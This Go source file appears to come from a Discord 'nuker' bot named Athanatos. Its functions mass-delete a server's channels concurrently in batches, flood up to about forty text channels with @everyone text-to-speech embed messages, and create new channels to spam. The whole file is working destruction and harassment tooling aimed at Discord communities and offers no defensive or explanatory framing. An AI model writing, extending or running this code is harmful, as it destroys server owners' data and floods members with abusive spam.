package creating

import (
	"Athanatos/core/env_helper"
	"Athanatos/core/requests"
	"Athanatos/core/utils"
	"encoding/json"
	"fmt"
	"sync"
	"time"

	"github.com/bwmarrin/discordgo"
)

func DeleteChannels(s *discordgo.Session, channels []*discordgo.Channel) {
	botPerms := utils.BotPermissionInteger(s, channels[0].GuildID)

	if botPerms&discordgo.PermissionManageChannels == 0 && botPerms&8 == 0 {
		fmt.Println("ERROR from DeleteChannels > Bot does not have permission to delete channels; nothing happened.")
		return
	}

	const batchSize = 40

	for i := 0; i < len(channels); i += batchSize {
		end := i + batchSize
		if end > len(channels) {
			end = len(channels)
		}
		batch := channels[i:end]

		var wg sync.WaitGroup
		wg.Add(len(batch))

		for _, channel := range batch {
			go func(ch *discordgo.Channel) {
				defer wg.Done()
				s.ChannelDelete(ch.ID)
			}(channel)
		}

		wg.Wait()
		time.Sleep(time.Second)
	}
}

func FloodExistingChannels(s *discordgo.Session, m *discordgo.MessageCreate, channels []*discordgo.Channel, _ string, avatarurl string) {

	EMBED_DESCRIPTION := env_helper.Env.EMBED_DESCRIPTION
	EMBED_TITLE := env_helper.Env.EMBED_TITLE
	EMBED_IMG_URL := env_helper.Env.EMBED_IMG_URL

	guild, err := s.State.Guild(m.GuildID)
	if err != nil {
		fmt.Println("Error getting guild: ", err)
		return
	}

	embed := discordgo.MessageEmbed{
		Title:       EMBED_TITLE,
		Description: EMBED_DESCRIPTION + "\n\n" + "> **Bot joined at: ** `" + fmt.Sprint(guild.JoinedAt) + "`\n\n",
		Color:       16777215,
		Thumbnail:   &discordgo.MessageEmbedThumbnail{URL: EMBED_IMG_URL},
	}

	messagePayload := discordgo.MessageSend{
		Content: "@everyone",
		Embeds:  []*discordgo.MessageEmbed{&embed},
		TTS:     true,
	}

	messageData, _ := json.Marshal(messagePayload)

	var wg sync.WaitGroup
	textChannels := 0

	for _, channel := range channels {
		if channel.Type != discordgo.ChannelTypeGuildText {
			continue
		}
		if textChannels > 40 {
			break
		}

		// Permission check
		if botPerms := utils.BotPermissionInteger(s, m.GuildID); botPerms&8 == 0 {

			perms, err := s.State.UserChannelPermissions(s.State.User.ID, channel.ID)
			if err != nil {
				continue
			}

			// Need SEND_MESSAGES perms
			if perms&discordgo.PermissionSendMessages != discordgo.PermissionSendMessages {
				continue
			}
		}
		textChannels++

		wg.Add(1)
		go func(ch *discordgo.Channel) {
			defer wg.Done()

			for i := 0; i < 10; i++ {
				requests.Sendhttp("https://discord.com/api/v9/channels/"+ch.ID+"/messages", "POST", messageData)
				time.Sleep(time.Second)
			}
		}(channel)
	}
	wg.Wait()
}

func TextSpam(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup, _ string, avatarurl string) {
	botPerms := utils.BotPermissionInteger(s, m.GuildID)

	if botPerms&16 == 0 && botPerms&8 == 0 {
		fmt.Println("ERROR from TextSpam > Bot does not have permission to spam channels; nothing happened.")
		return
	}

	CHANNEL_NAME := env_helper.Env.CHANNEL_NAME
	EMBED_DESCRIPTION := env_helper.Env.EMBED_DESCRIPTION
	EMBED_TITLE := env_helper.Env.EMBED_TITLE
	EMBED_IMG_URL := env_helper.Env.EMBED_IMG_URL

	CHANNEL_NAME = utils.TruncString(CHANNEL_NAME, 100)
	EMBED_DESCRIPTION = utils.TruncString(EMBED_DESCRIPTION, 4096)
	EMBED_TITLE = utils.TruncString(EMBED_TITLE, 256)

	guild, err := s.State.Guild(m.GuildID)
	if err != nil {
		fmt.Println("Error getting guild: ", err)
		return
	}

	thumbnail := discordgo.MessageEmbedThumbnail{
		URL: EMBED_IMG_URL,
	}

	embed := discordgo.MessageEmbed{
		Title:       EMBED_TITLE,
		Description: EMBED_DESCRIPTION + "\n\n" + "> **Bot joined at: ** " + "`" + fmt.Sprint(guild.JoinedAt) + "`\n\n",
		Color:       16777215,
		Thumbnail:   &thumbnail,
	}

	dataMsg := discordgo.MessageSend{
		Content: "@everyone",
		Embeds:  []*discordgo.MessageEmbed{&embed},
		TTS:     true,
	}

	dataMap := map[string]string{"name": string(CHANNEL_NAME), "type": "0"}
	jsonData, _ := json.Marshal(dataMap)

	data := requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/channels", "POST", jsonData)

	type ResponseData struct {
		ID string `json:"id"`
	}

	var responseData ResponseData
	err = json.Unmarshal([]byte(data), &responseData)
	if err != nil {
		fmt.Println("There's an error while decoding JSON:", err)
		return
	}

	time.Sleep(time.Second)

	type ResponseDataHook struct {
		URL string `json:"url"`
	}

	jsonData, _ = json.Marshal(dataMsg)

	for i := 0; i < 10; i++ {
		requests.Sendhttp("https://discord.com/api/v9/channels/"+responseData.ID+"/messages", "POST", jsonData)
		time.Sleep(time.Second)
	}
}
